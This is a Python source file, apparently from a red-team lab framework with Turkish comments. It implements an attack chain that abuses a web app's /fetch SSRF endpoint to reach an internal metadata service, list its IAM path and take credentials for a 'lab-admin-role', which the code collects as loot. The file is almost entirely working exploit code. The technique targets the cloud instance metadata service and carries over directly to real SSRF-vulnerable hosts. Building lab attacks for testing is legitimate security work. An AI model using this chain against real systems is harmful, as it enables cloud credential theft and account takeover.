"""redteam/ssrf_chain.py - SSRF -> ic servis -> sahte cloud IAM (bulut ele gecirme)."""
from __future__ import annotations

from typing import Dict

import requests

from .base import Attack, AttackResult, Step

INTERNAL = "http://127.0.0.1:5002"


class SsrfCloudTakeover(Attack):
    id = "ssrf-pivot"
    name = "SSRF -> ic metadata -> IAM kimlik hirsizligi (bulut ele gecirme)"
    tier = "S"
    treatment = "CANLI"
    desc = ("Web hedefinin SSRF ucu ile ic aga pivot yapip sahte bulut "
            "metadata servisinden gecici IAM kimlik bilgisi calar.")

    def _ssrf(self, webbase, url):
        return requests.get(webbase + "/fetch", params={"url": url}, timeout=8)

    def run(self, targets: Dict[str, str]) -> AttackResult:
        web = targets["webapp"]
        r = AttackResult(self.name, False)

        # 1) SSRF ile ic servise pivot
        r1 = self._ssrf(web, INTERNAL + "/")
        r.steps.append(Step("SSRF pivot",
                            "Web hedefine ic servisi ({}) cektirdik.".format(INTERNAL)))
        # 2) Metadata dizinini listele
        self._ssrf(web, INTERNAL + "/latest/meta-data/")
        r.steps.append(Step("Metadata kesfi",
                            "iam/security-credentials/ yolu bulundu."))
        # 3) IAM kimlik bilgisini cal
        r3 = self._ssrf(web,
                        INTERNAL + "/latest/meta-data/iam/security-credentials/lab-admin-role")
        body = r3.text
        if "AccessKeyId" in body:
            r.loot.append("Calinan IAM kimlik bilgisi (sahte): " + body.strip()[:120])
            r.steps.append(Step("IAM kimlik hirsizligi",
                                "Gecici kimlik bilgisi SSRF ile disari cikarildi."))
            r.success = True
            r.note = "SSRF -> metadata -> IAM zinciri tamamlandi (bulut ele gecirme)."
        else:
            r.note = "Metadata erisimi basarisiz."
        return r
